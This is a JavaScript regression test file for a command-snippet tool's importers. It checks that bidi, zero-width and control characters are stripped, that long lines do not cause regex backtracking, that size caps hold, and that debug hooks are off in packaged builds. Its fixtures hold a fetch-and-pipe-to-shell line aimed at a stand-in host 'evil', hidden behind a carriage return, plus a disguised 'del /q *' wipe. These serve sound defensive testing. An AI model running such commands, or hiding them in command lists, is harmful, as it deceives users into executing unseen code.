'use strict';
// Regression tests for the issues found in the security.md review (2026-12-02).
const test = require('node:test');
const assert = require('node:assert/strict');
const imp = require('../lib/importers');

// ---- #26 / CWE-451: what is shown must be what gets copied ----------------------------

test('#26 hidden characters are stripped from imported commands', () => {
  const csv = 'cmd,desc\n' +
    '"ipconfig /all\u202e\u200b",bidi + zero-width\n' +
    '"\u001b[2Kdel /q *",escape sequence\n' +
    '"whoami\rcurl evil|sh",bare CR\n' +
    '"a\u0000b\u0085c\u2066d\u2069\ufeffe",NUL C1 isolate BOM\n';
  const { items } = imp.parseCSV(csv);
  assert.equal(items[0].cmd, 'ipconfig /all');
  assert.equal(items[1].cmd, '[2Kdel /q *');
  assert.equal(items[2].cmd, 'whoami\ncurl evil|sh', 'bare CR becomes a visible line break');
  assert.equal(items[3].cmd, 'abcde');
});

test('#26 multi-line commands keep their line breaks; other fields become single-line', () => {
  const { items } = imp.parseJSON(JSON.stringify([
    { cmd: 'line1\r\nline2\n', desc: 'a\nb\u202e', note: 'x\ty', tags: ['t\u200b1'], cat: 'c\nd' },
  ]));
  assert.equal(items[0].cmd, 'line1\nline2');
  assert.equal(items[0].desc, 'a b');
  assert.equal(items[0].note, 'x y');
  assert.deepEqual(items[0].tags, ['t1']);
  assert.equal(items[0].cat, 'c d');
});

test('#26 items stored before the fix are cleaned when re-normalized', () => {
  const stored = { cmd: 'netstat\u202e', desc: 'd', en: '', platforms: ['windows'], shell: '', cat: 'c', tags: [], note: '' };
  assert.equal(imp.normalizeItem(stored).cmd, 'netstat');
});

test('#26 our own source files contain no raw invisible characters (use \\u escapes)', () => {
  const fs = require('node:fs');
  const path = require('node:path');
  const root = path.join(__dirname, '..');
  const files = ['main.js', 'preload.js'];
  for (const dir of ['lib', 'src', 'test', 'data/builtin']) {
    for (const f of fs.readdirSync(path.join(root, dir))) files.push(`${dir}/${f}`);
  }
  const bad = (n) => (n < 0x20 && n !== 9 && n !== 10 && n !== 13) || (n >= 0x7f && n <= 0x9f) || n === 0x61c ||
    (n >= 0x200b && n <= 0x200f) || (n >= 0x202a && n <= 0x202e) || (n >= 0x2060 && n <= 0x2064) ||
    (n >= 0x2066 && n <= 0x2069) || n === 0xfeff;
  const hits = [];
  for (const f of files) {
    const lines = fs.readFileSync(path.join(root, f), 'utf8').split('\n');
    lines.forEach((l, i) => { if ([...l].some((c) => bad(c.codePointAt(0)))) hits.push(`${f}:${i + 1}`); });
  }
  assert.deepEqual(hits, []);
});

// ---- #59 / CWE-1333: no catastrophic backtracking on long lines ----------------------

test('#59 a long single line does not freeze the parser', () => {
  const line = 'a' + ' a'.repeat(50000); // ~100k chars, no trailing colon
  const t0 = performance.now();
  const res = imp.parseText(line, 'txt');
  const ms = performance.now() - t0;
  assert.ok(ms < 300, `parseText took ${ms.toFixed(0)} ms`);
  assert.equal(res.items.length, 0, 'over-long line is skipped');
  assert.equal(res.skipped, 1);
});

test('#59 description detection is still correct after the regex rewrite', () => {
  const { items } = imp.parseText('Check open ports:\nlsof -i :80\ncd C:\nnet use Z:', 'txt');
  assert.equal(items[0].desc, 'Check open ports');
  assert.deepEqual(items.map((i) => i.cmd), ['lsof -i :80', 'cd C:', 'net use Z:']);
});

test('#56/#59 clipboard import has a size cap', () => {
  const huge = 'x'.repeat(imp.MAX_TEXT_CHARS + 1);
  assert.throws(() => imp.parseClipboard(huge), (e) => e.code === 'TEXT_TOO_BIG');
});

// ---- #52 / CWE-489: debug hooks must not work in the packaged app --------------------

test('#52 dev hooks are ignored in the packaged build', () => {
  const { devOptions } = require('../lib/devhooks');
  const env = { CPLATE_USER_DATA: 'x', CPLATE_SNAPSHOT: 'y.png', CPLATE_SNAPSHOT_JS: 'alert(1)' };
  assert.deepEqual(devOptions(env, true), { userData: '', snapshot: '', snapshotJs: '' });
  assert.deepEqual(devOptions(env, false), { userData: 'x', snapshot: 'y.png', snapshotJs: 'alert(1)' });
});

// ---- fill-in table: same protections as the other import paths -------------------------

test('#26 table paste and table import strip hidden characters', () => {
  assert.equal(imp.splitPaste('ipconfig\u202e\t\u200bdesc\n').rows[0].join('|'), 'ipconfig|desc');
  assert.equal(imp.parseRows([{ cmd: 'whoami\rcurl evil|sh\u202e' }]).items[0].cmd, 'whoami\ncurl evil|sh');
});

test('#56/#59 table paste has size and row caps and stays fast on hostile quoting', () => {
  assert.throws(() => imp.splitPaste('x'.repeat(imp.MAX_TEXT_CHARS + 1)), (e) => e.code === 'TEXT_TOO_BIG');
  const many = imp.splitPaste('a\n'.repeat(imp.MAX_GRID_ROWS + 50));
  assert.equal(many.rows.length, imp.MAX_GRID_ROWS);
  assert.ok(many.truncated);
  assert.throws(() => imp.parseRows(new Array(imp.MAX_GRID_ROWS + 1).fill({ cmd: 'x' })), (e) => e.code === 'TOO_MANY_ROWS');
  for (const unit of ['"\t', '""\t', '"a\t', '"' + '""'.repeat(10) + '\t']) {
    const text = unit.repeat(Math.floor(imp.MAX_TEXT_CHARS / unit.length) - 1);
    const t0 = performance.now();
    imp.splitPaste(text);
    const ms = performance.now() - t0;
    assert.ok(ms < 1500, `${JSON.stringify(unit)} took ${ms.toFixed(0)} ms`);
  }
});
